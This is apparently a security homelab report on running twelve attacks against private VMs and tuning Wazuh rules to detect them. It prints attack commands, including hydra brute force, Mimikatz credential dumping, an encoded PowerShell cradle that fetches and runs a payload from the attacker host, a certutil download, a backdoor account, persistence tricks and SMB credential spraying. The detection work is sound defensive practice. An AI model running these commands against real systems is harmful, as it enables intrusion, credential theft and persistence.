# Wazuh SOC Homelab — Phase 1 & Phase 2 Attack Execution & Detection Report

> **Author:** Jaswanth  
> **Lab Version:** Wazuh `v4.14.8` (All-in-One)  
> **Last Updated:** December 2026  
> **Status:** Phase 2 Complete — 11/12 Core Attack Objectives Detected (91.7%)

---

## 1. Executive Summary

This report documents the design, execution, custom detection engineering, and evaluation of a three-VM Security Operations Center (SOC) homelab built on **Wazuh SIEM/XDR** inside an isolated QEMU/KVM NAT network (`192.168.100.0/24`).

- **Phase 1 Baseline (Attacks 1–5):** Evaluated Wazuh out-of-the-box detection across SSH brute force, Nmap port scanning, RDP brute force, Mimikatz credential dumping, and EICAR file dropping — achieving **3/5 (60%)** full detections.
- **Phase 2 Expansion & Remediation (Attack 4 + Attacks 6–12):** Integrated **Sysmon** (`Microsoft-Windows-Sysmon/Operational`), real-time Linux **FIM** (`syscheck` with `realtime="yes"`), and custom rules (`100100`–`100110`) in `/var/ossec/etc/rules/local_rules.xml`. This **remediated Attack 4** (credential dumping) and expanded coverage across encoded PowerShell, scheduled tasks, crontab tampering, local account creation, registry persistence, LOLBin ingress transfer, and SMB lateral movement — bringing overall detection coverage to **11/12 (91.7%)**.

For full architecture diagrams, VM specs, and deployment scripts, see [`setup-and-lab-architecture/architecture.md`](../setup-and-lab-architecture/architecture.md). For complete supporting screenshots, browse [`screenshots/`](../screenshots/).

### Environment Snapshot

| Host | OS | IP Address | Role |
| :--- | :--- | :--- | :--- |
| `bercht-2009` (`wazuh-server`) | Ubuntu Linux | `192.168.100.179` | Wazuh Manager, Indexer & Dashboard (`v4.14.8`) |
| `kali-attacker` | Kali Linux | `192.168.100.204` | Attacker host + monitored Linux agent |
| `win10-victim` (`DESKTOP-72VL7SS`) | Windows 10 | `192.168.100.81` | Monitored Windows endpoint (victim) |

- **Telemetry Channels:** Windows Security EventChannel (`4688` w/ command lines, `4720`, `4625`), Sysmon (`Microsoft-Windows-Sysmon/Operational`), Linux auth/`sudo`, and FIM (`syscheck` with `realtime="yes"`).
- **Custom Rules File:** `/var/ossec/etc/rules/local_rules.xml` (reference copy: [`setup-and-lab-architecture/local_rules.xml`](../setup-and-lab-architecture/local_rules.xml)).

---

## 2. Attack Coverage Matrix

| Attack # | Attack Name / Technique | Source → Target | MITRE ATT&CK | Wazuh Rule ID | Level | Telemetry Source | Status |
| :--- | :--- | :--- | :--- | :--- | :---: | :--- | :--- |
| **Attack 1** | SSH Brute Force | `kali-attacker` → `127.0.0.1` | `T1110.001` | `5712` | **10** | Linux `sshd` auth logs | **Detected** |
| **Attack 2** | Network Port Scan (`nmap -sS -sV`) | `kali-attacker` → `win10-victim` | `T1046` | `60642` / `67027` *(noise only)* | **3** | Windows Event Log (no network sensor) | **Not Detected (Gap)** |
| **Attack 3** | RDP Brute Force | `kali-attacker` → `win10-victim` | `T1110.001` | Event `4625` alerts | — | Windows Security Event ID `4625` | **Detected** |
| **Attack 4** | Credential Dumping (Mimikatz) *(Phase 1 → Remediated)* | Local on `win10-victim` | `T1003` | `100100`, `100101` *(was `67027`)* | **12** | Sysmon EID `1` & Windows Event ID `4688` | **Completed (Remediated)** |
| **Attack 5** | Malware File Drop (EICAR) | Local on `win10-victim` | `T1204.002` | `syscheck` FIM alerts | — | Wazuh FIM / `syscheck` | **Detected** |
| **Attack 6** | Encoded PowerShell Execution | Local on `win10-victim` | `T1059.001` | `100103` *(if_sid `67027`)* | **12** | Windows Event ID `4688` | **Completed** |
| **Attack 7** | Scheduled Task Persistence (`schtasks`) | Local on `win10-victim` | `T1053.005` | `100104` *(if_sid `67027`)* | **10** | Windows Event ID `4688` | **Completed** |
| **Attack 8** | Crontab / FIM Persistence (`/etc/crontab`) | Local on `kali-attacker` | `T1053.003` | `550` (+ `5402` sudo) | **7** | Wazuh FIM / `syscheck` (`realtime="yes"`) | **Completed** |
| **Attack 9** | Local Account Creation (`net user backdoor /add`) | Local on `win10-victim` | `T1136.001` | `100105` *(if_sid `67027`)* | **10** | Windows Event ID `4688` & `4720` | **Completed** |
| **Attack 10** | Registry Run-Key Persistence (`HKCU\...\Run`) | Local on `win10-victim` | `T1547.001` | `92302` / `92041` *(built-in)*; `100106` *(custom)* | **6 / 10 / 12** | Sysmon Event ID `13` | **Completed** |
| **Attack 11a** | PowerShell HTTP C2 Beacon *(Original — Blocked)* | `win10-victim` → `kali-attacker` | `T1071.001` | `100107` / `100108` *(did not fire)* | **3 / 12** | Sysmon Event ID `3` (`rule: null`) | **Pivoted → 11b** |
| **Attack 11b** | Ingress Tool Transfer (`certutil.exe`) *(Replacement)* | `win10-victim` ← `kali-attacker` | `T1105` | `100109` *(if_sid `67027`)* | **12** | Windows Event ID `4688` | **Completed** |
| **Attack 12** | SMB Lateral Movement & Share Enumeration | `kali-attacker` → `win10-victim` | `T1021.002`, `T1135` | `100110` *(if_sid `60122`)* | **10** | Windows Event ID `4625` (Logon Type `3`) | **Completed** |

> **Detection Score:** Phase 1 baseline `3/5` (60%) → Combined final score **`11/12` (91.7%)** across unique attack objectives (excluding Attack 11a, superseded by Attack 11b).

---

## 3. Detailed Walkthrough per Attack

Each entry below intentionally embeds **one primary proof-of-evidence screenshot**. Additional terminal captures, attacker-side views, and dashboard variants are stored in [`screenshots/`](../screenshots/).

---

### Attack 1 — SSH Brute Force (`T1110.001`) · **Detected**

- **Commands Used** ([`01_ssh_bruteforce.sh`](../attacks/01_ssh_bruteforce.sh)):
  ```bash
  hydra -l lab-user-does-not-exist -P /usr/share/wordlists/rockyou.txt -t 4 ssh://127.0.0.1
  ```
- **What Happens If Undetected:** An attacker running automated password guessing against SSH can eventually gain unauthorized shell access, harvest local credentials, install persistent backdoors, or pivot deeper into the internal subnet — all while `sshd` authentication noise blends into routine logs.
- **Detection:** Built-in Wazuh Rule `5712` (Level `10`, *"sshd: brute force trying to get access to the system. Non existent user."*) fired **3 hits** on `kali-attacker`.
- **Additional Evidence:** [baseline](../screenshots/attack1-dashboard-before.png) · [kali commands](../screenshots/attack1-kali-commands.png) · [single alert](../screenshots/attack1-alert-nonexistent-user.png)

![Attack 1 proof — SSH brute force Rule 5712 alerts](../screenshots/attack1-dashboard-alerts.png)

---

### Attack 2 — Network Port Scan (`T1046`) · **Not Detected (Host-Based Gap)**

- **Commands Used** ([`02_nmap_scan.sh`](../attacks/02_nmap_scan.sh)):
  ```bash
  nmap -sS -sV -p- 192.168.100.81
  ```
- **What Happens If Undetected:** Full-port SYN scanning reveals exposed services and software versions (RDP, SMB, WinRM, unpatched daemons), giving an attacker the exact blueprint needed to select targeted exploits and brute-force entry points without raising host alarms.
- **Detection:** Routine Windows telemetry only (Rules `60642` and `67027`, Level `3`). Because Wazuh analyzes OS logs rather than raw wire traffic, a TCP SYN scan leaving no login or process event goes unalerted without a network sensor (e.g., Suricata) or firewall drop logging.
- **Additional Evidence:** [nmap output](../screenshots/attack2-nmap-output.png) · [stealth scan before](../screenshots/attack2-stealth-scan-before.png) · [victim report](../screenshots/attack2-nmap-victim-report.png) · [dashboard 2](../screenshots/attack2-dashboard-during-scan-2.png)

![Attack 2 proof — Background telemetry only during Nmap SYN scan](../screenshots/attack2-dashboard-during-scan.png)

---

### Attack 3 — RDP Brute Force (`T1110.001`) · **Detected**

- **Commands Used** ([`03_rdp_bruteforce.sh`](../attacks/03_rdp_bruteforce.sh)):
  ```bash
  hydra -l <winuser> -P /tmp/rdp-wordlist.txt -t 2 -w 3 rdp://192.168.100.81
  ```
- **What Happens If Undetected:** Successful RDP compromise gives an attacker full interactive GUI control over the Windows endpoint — enabling direct tool staging, credential dumping, disabling defenses, or deploying ransomware across the host and accessible shares.
- **Detection:** Windows Security Event ID `4625` (failed logon, Logon Type `3`) flooded the dashboard with clear attribution: targeted account (`bercht`) and attacker source IP (`192.168.100.204`) on `DESKTOP-72VL7SS`.
- **Additional Evidence:** [kali commands](../screenshots/attack3-kali-commands.png) · [4625 flood dashboard](../screenshots/attack3-dashboard-4625-flood.png)

![Attack 3 proof — Event 4625 alert detail attributing attacker IP 192.168.100.204](../screenshots/attack3-alert-detail-attacker-ip.png)

---

### Attack 4 — Credential Dumping with Mimikatz (`T1003`) · **Completed (Phase 1 Remediated)**

- **Phase 1 Status:** Partial — only generic process creation (`67027`, Level `3`) fired, with no high-severity credential-dumping rule.
- **Commands Used** ([`04_mimikatz_commands.txt`](../attacks/04_mimikatz_commands.txt)):
  ```powershell
  # Safe verification trigger (Event 4688 -> Rule 100101)
  cmd.exe /c "echo mimikatz sekurlsa::"

  # Direct execution (Sysmon EID 1 + Event 4688 -> Rules 100100 & 100101)
  C:\Windows\Temp\mimikatz.exe
  # Interactive Phase 1 commands:
  # mimikatz # privilege::debug
  # mimikatz # sekurlsa::logonpasswords
  ```
- **What Happens If Undetected:** Credential dumpers extract plaintext passwords, NTLM hashes, and Kerberos tickets directly from LSASS memory. Attackers can immediately move laterally using stolen credentials (*Pass-the-Hash* / *Pass-the-Ticket*) and escalate to Domain Admin without triggering password-guessing alerts.
- **Detection (Remediated):**
  - Custom Rule `100100` (Level `12`): *"Mimikatz execution detected via Sysmon (Image: `C:\Windows\Temp\mimikatz.exe`)"*
  - Custom Rule `100101` (Level `12`): *"Credential dumping command detected (Event 4688)"* — matched both `cmd.exe /c "echo mimikatz sekurlsa::"` and `C:\Windows\Temp\mimikatz.exe`.
- **Additional Evidence:** [Phase 1 console](../screenshots/attack4-mimikatz-console.png) · [Phase 1 dashboard](../screenshots/attack4-dashboard-process-alert.png) · [Phase 1 detail](../screenshots/attack4-alert-detail-process.png) · [Sysmon verification](../screenshots/attack4-sysmon-net-verification.png)

![Attack 4 proof — Custom Rules 100100 and 100101 firing at Level 12](../screenshots/attack4-remediation-rules-100100-100101.png)

---

### Attack 5 — Malware File Drop / EICAR Test File (`T1204.002`) · **Detected**

- **Commands Used** ([`05_eicar_drop.ps1`](../attacks/05_eicar_drop.ps1)):
  ```powershell
  Invoke-WebRequest -Uri "https://secure.eicar.org/eicar.com.txt" -OutFile C:\Windows\Temp\eicar.txt
  ```
- **What Happens If Undetected:** Staged executables, scripts, or ransomware payloads dropped in writable folders like `C:\Windows\Temp` remain dormant until triggered by the attacker, a user, or a scheduled task — potentially leading to full system encryption, spyware execution, or remote access trojan installation.
- **Detection:** Wazuh File Integrity Monitoring (`syscheck`) on `win10-victim` immediately recorded both file **added** and **deleted** events with path and cryptographic hash metadata for threat-intelligence enrichment.

![Attack 5 proof — Wazuh FIM dashboard detecting EICAR drop and deletion](../screenshots/attack5-dashboard-fim-hash.png)

---

### Attack 6 — Encoded PowerShell Execution (`T1059.001`) · **Completed**

- **Commands Used** ([`06_encoded_powershell.ps1`](../attacks/06_encoded_powershell.ps1)):
  ```powershell
  powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEAMAAwAC4AMgAwADQAOgA4ADAAMAAwAC8AcABhAHkAbABvAGEAZAAuAHAAcwAxACcAKQA=
  ```
  *Decoded UTF-16LE payload:*
  ```powershell
  IEX (New-Object Net.WebClient).DownloadString('http://192.168.100.204:8000/payload.ps1')
  ```
- **What Happens If Undetected:** Attackers abuse Base64 encoding and `-W Hidden` flags to evade naive string signatures and run fileless download-and-execute cradles directly in memory — delivering post-exploitation frameworks (e.g., Cobalt Strike, Sliver, reverse shells) without writing malware to disk.
- **Detection:** Initially logged only as Rule `67027` (Level `3`). After adding custom Rule `100103` (Level `12`, `if_sid 67027`, MITRE `T1059.001`), the alert escalated immediately with full command-line visibility (`2026-12-24T18:11:26.286+0530`).
- **Additional Evidence:** [baseline 67027 terminal](../screenshots/attack6-terminal-baseline-67027.png) · [rule 100103 terminal](../screenshots/attack6-terminal-rule-100103.png)

![Attack 6 proof — Custom Rule 100103 alert for encoded PowerShell](../screenshots/attack6-dashboard-rule-100103.png)

---

### Attack 7 — Scheduled Task Persistence (`T1053.005`) · **Completed**

- **Commands Used** ([`07_scheduled_task_persistence.ps1`](../attacks/07_scheduled_task_persistence.ps1)):
  ```powershell
  schtasks /create /tn "WindowsUpdater" /tr "cmd.exe /c calc.exe" /sc onlogon /f
  schtasks /query /tn "WindowsUpdater"
  ```
- **What Happens If Undetected:** Masqueraded tasks (e.g., `WindowsUpdater`) guarantee malicious code automatically re-executes at every logon or boot — surviving reboots, credential resets, and manual process termination, and allowing long-term attacker dwell time.
- **Detection:** Custom Rule `100104` (Level `10`, `if_sid 67027`, MITRE `T1053.005`) captured the full `schtasks.exe /create` command line at `2026-12-24T18:23:56.723+0530`.
- **Additional Evidence:** [win10 cmd](../screenshots/attack7-win10-schtasks-cmd.png) · [rule 100104 terminal](../screenshots/attack7-terminal-rule-100104.png)

![Attack 7 proof — Custom Rule 100104 alert for scheduled task creation](../screenshots/attack7-dashboard-rule-100104.png)

---

### Attack 8 — Linux Crontab / FIM Persistence (`T1053.003`) · **Completed**

- **Commands Used** ([`08_crontab_fim_persistence.sh`](../attacks/08_crontab_fim_persistence.sh)):
  ```bash
  sudo cp /etc/crontab /etc/crontab.bak
  echo '# * * * * * root /bin/true # wazuh-attack8-test' | sudo tee -a /etc/crontab
  echo '# wazuh-attack8-realtime-test' | sudo tee -a /etc/crontab
  ```
- **What Happens If Undetected:** Unauthorized edits to `/etc/crontab` allow root-level recurring execution of reverse shells, cryptominers, or exfiltration scripts every minute — silently maintaining privileged persistence across system reboots.
- **Detection:** Built-in Wazuh FIM Rule `550` (Level `7`, `syscheck.path: "/etc/crontab"`, `event: "modified"`) captured exact line-level `syscheck.diff` entries, accompanied by Rule `5402` (Level `3`) for `sudo`.
- **Key Operational Lesson:** After restarting `wazuh-agent`, `wazuh-syscheckd` must complete its initial baseline scan before real-time `inotify` alerts fire for newly modified files.
- **Additional Evidence:** [Rule 550 dashboard](../screenshots/attack8-dashboard-fim-rule-550.png)

![Attack 8 proof — Rule 550 real-time FIM diff for /etc/crontab](../screenshots/attack8-terminal-fim-crontab-diff.png)

---

### Attack 9 — Local Account Creation (`T1136.001`) · **Completed**

- **Commands Used** ([`09_local_account_creation.ps1`](../attacks/09_local_account_creation.ps1)):
  ```powershell
  net user backdoor P@ssw0rd123! /add
  net user backdoor
  ```
- **What Happens If Undetected:** Rogue local accounts give attackers resilient backup access even if the originally compromised password is changed or the initial foothold is cleaned up. If subsequently added to `Administrators` or `Remote Desktop Users`, the attacker retains full privileged control.
- **Detection:** Custom Rule `100105` (Level `10`, `if_sid 67027`, MITRE `T1136.001`) matched the `net1 user backdoor ... /add` command line in Event ID `4688` at `2026-12-24T18:47:07.530+0530` alongside native Event ID `4720`.
- **Additional Evidence:** [win10 cmd](../screenshots/attack9-win10-net-user-cmd.png) · [rule 100105 terminal](../screenshots/attack9-terminal-rule-100105.png)

![Attack 9 proof — Custom Rule 100105 alert for local account creation](../screenshots/attack9-dashboard-rule-100105.png)

---

### Attack 10 — Registry Run-Key Persistence (`T1547.001`) · **Completed**

- **Commands Used** ([`10_registry_run_key.ps1`](../attacks/10_registry_run_key.ps1)):
  ```powershell
  reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WazuhTestPersist" /t REG_SZ /d "C:\Windows\System32\calc.exe" /f
  reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WazuhTestPersist"
  ```
- **What Happens If Undetected:** Writing executables to `HKCU\...\CurrentVersion\Run` requires no administrator rights and silently relaunches attacker tooling every time the targeted user logs in — surviving reboots and remaining hidden from casual inspection of Startup folders.
- **Detection:** Sysmon Event ID `13` triggered built-in Rules **`92302`** (Level `6`, `sysmon_eid13_detections`, MITRE `T1547.001`) and **`92041`** (Level `10`, `sysmon_eid1_detections`), capturing the exact `targetObject` (`...\Run\WazuhTestPersist`) and value (`C:\Windows\System32\calc.exe`). Custom Rule **`100106`** (Level `12`, `if_group sysmon_eid13_detections|sysmon_event_13`) elevates Run-key writes to high severity.
- **Additional Evidence:** [win10 reg add cmd](../screenshots/attack10-win10-reg-add-cmd.png)

![Attack 10 proof — Sysmon Event ID 13 alerts showing targetObject and value](../screenshots/attack10-terminal-sysmon-eid13.png)

---

### Attack 11b — Ingress Tool Transfer via `certutil.exe` (`T1105`) · **Completed**

*(Replaces blocked Attack 11a — see [Section 4](#4-troubleshooting-case-study--attack-11a-sysmon-event-id-3-rule-null) below.)*

- **Commands Used** ([`11b_certutil_download.ps1`](../attacks/11b_certutil_download.ps1)):
  ```bash
  # On kali-attacker (192.168.100.204)
  echo "wazuh-attack11-test" > payload.txt
  sudo python3 -m http.server 80
  ```
  ```powershell
  # On win10-victim (192.168.100.81)
  certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt C:\Windows\Temp\payload.txt
  Get-Content C:\Windows\Temp\payload.txt
  ```
- **What Happens If Undetected:** Attackers routinely abuse signed Windows *Living-off-the-Land Binaries* (LOLBins) like `certutil.exe` to bypass application allowlisting and fetch second-stage implants, credential dumpers, or ransomware directly from attacker-controlled HTTP servers.
- **Detection:** Custom Rule `100109` (Level `12`, `if_sid 67027`, MITRE `T1105`) generated **4 alerts** capturing the exact `certutil.exe` command line, attacker URL (`http://192.168.100.204/payload.txt`), and destination path (`C:\Windows\Temp\payload.txt`).
- **Additional Evidence:** [win10 + kali commands](../screenshots/attack11-win10-kali-beacon-and-certutil.png) · [archives.json + rule 100109 terminal](../screenshots/attack11-terminal-archives-and-rule-100109.png)

![Attack 11 proof — Custom Rule 100109 alerts for certutil.exe download](../screenshots/attack11-dashboard-rule-100109.png)

---

### Attack 12 — SMB Lateral Movement & Share Enumeration (`T1021.002`, `T1135`) · **Completed**

- **Commands Used** ([`12_smb_lateral_movement.sh`](../attacks/12_smb_lateral_movement.sh)):
  ```bash
  nmap -p 445 --script smb-enum-shares 192.168.100.81
  smbclient -L //192.168.100.81 -N
  smbclient //192.168.100.81/ADMIN\$ -U bercht%WrongPass123! -c "exit"
  smbclient //192.168.100.81/ADMIN\$ -U Administrator%WrongPass123! -c "exit"
  smbclient //192.168.100.81/C\$ -U backdoor%WrongPass123! -c "exit"
  ```
- **What Happens If Undetected:** Open SMB (`445/tcp`) with accessible admin shares (`ADMIN$`, `C$`) enables attackers to enumerate network assets, spray credentials, transfer payloads across hosts, and execute remote services laterally across an entire enterprise LAN.
- **Detection:** Custom Rule `100110` (Level `10`, `if_sid 60122`, MITRE `T1021.002` / `T1135`) fired **3 alerts** on Windows Event ID `4625` (`logonType: 3`), attributing all failed attempts against `bercht`, `Administrator`, and `backdoor` to `192.168.100.204`.
- **Additional Evidence:** [rule 100110 terminal](../screenshots/attack12-terminal-rule-100110.png)

![Attack 12 proof — Custom Rule 100110 alerts for SMB failed network logons](../screenshots/attack12-dashboard-rule-100110.png)

---

## 4. Troubleshooting Case Study — Attack 11a (Sysmon Event ID 3 `rule: null`)

### Scenario
The original Attack 11 ([`11a_c2_beacon_powershell.ps1`](../attacks/11a_c2_beacon_powershell.ps1)) simulated a PowerShell HTTP C2 beacon (`T1071.001`) calling `http://192.168.100.204/beacon` every 15 seconds for 6 iterations from `win10-victim` to a `python3 -m http.server 80` listener on `kali-attacker`.

### Investigation & Root Cause
1. Sysmon Event ID `3` successfully logged all outbound TCP connections locally on `win10-victim`.
2. Custom correlation Rules `100107` (Level `3`) and `100108` (Level `12`) never fired in `alerts.json`.
3. Temporarily enabling `<logall_json>yes</logall_json>` in `/var/ossec/etc/ossec.conf` confirmed that the events **did arrive** at `bercht-2009` inside `/var/ossec/logs/archives/archives.json`:
   ```json
   {
     "rule": null,
     "level": null,
     "groups": null,
     "eventID": "3",
     "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "dstIp": "192.168.100.204"
   }
   ```
4. **Root Cause:** No base decoder/parent rule matched this Sysmon Event ID `3` payload (`rule`, `level`, and `groups` all evaluated to `null`), preventing child rules `100107`/`100108` from evaluating.

### Resolution & Verification
- Reverted `<logall_json>no</logall_json>` immediately to prevent unbounded disk growth from archive logging.
- Validated rule syntax with `sudo /var/ossec/bin/wazuh-analysisd -t` and restarted `wazuh-manager`.
- Pivoted Attack 11 to the reliable Event ID `4688` LOLBin technique **Attack 11b (`certutil.exe`, `T1105`)**, verifying detection via Rule `100109`.
- Evidence captured in [`screenshots/attack11-terminal-archives-and-rule-100109.png`](../screenshots/attack11-terminal-archives-and-rule-100109.png).

---

## 5. Cleanup & Hardening Recommendations

### Lab Artifact Cleanup Checklist
Run these commands to return the lab endpoints to a clean baseline:

- **`win10-victim` (elevated PowerShell):**
  ```powershell
  net user backdoor /delete
  reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WazuhTestPersist" /f
  schtasks /delete /tn "WindowsUpdater" /f
  Remove-Item C:\Windows\Temp\payload.txt -Force -ErrorAction SilentlyContinue
  certutil.exe -urlcache -split -f http://192.168.100.204/payload.txt delete
  ```
- **`kali-attacker`:**
  ```bash
  sudo mv /etc/crontab.bak /etc/crontab
  rm -f ~/payload.txt
  ```
- **`bercht-2009` (`wazuh-server`):**
  ```bash
  # Confirm logall_json is disabled to preserve disk space
  grep -E "logall(_json)?" /var/ossec/etc/ossec.conf
  ```

### Defensive Hardening Roadmap

| Gap / Finding | Recommended Control |
| :--- | :--- |
| Inbound TCP SYN scan blind spot (Attack 2) | Deploy **Suricata** IDS integrated with Wazuh, or enable Windows Firewall dropped-packet logging with burst correlation rules. |
| Sysmon Event ID 3 `rule: null` (Attack 11a) | Verify Sysmon EventChannel parent rules (`61605` / `sysmon_event3`) or match directly on `win.system.eventID` in custom rules, then test with `wazuh-logtest`. |
| Event ID `4673` not logged by default (Attack 4) | Enable Sensitive Privilege Use auditing: `auditpol /set /subcategory:"Sensitive Privilege Use" /success:enable /failure:enable`. |
| Unenriched file hashes (Attack 5) | Enable Wazuh **VirusTotal** integration for automatic hash reputation lookups on `syscheck` alerts. |
| Individual `4625` alerts without aggregation (Attack 3 / 12) | Add a frequency/timeframe correlation rule aggregating repeated Event `4625` failures from the same `srcIp` into a single high-severity incident. |
| LOLBin & SMB exposure (Attacks 11b / 12) | Restrict `certutil.exe` outbound access via WDAC/AppLocker, disable legacy SMBv1/anonymous shares, and segment admin shares behind host firewall rules. |

---

## 6. Disclaimer

> All attacks documented in this report were executed strictly inside an **isolated, private virtual lab** against systems owned by the author. **No external networks or third-party systems were targeted.** Scripts are provided solely for educational and defensive validation purposes.
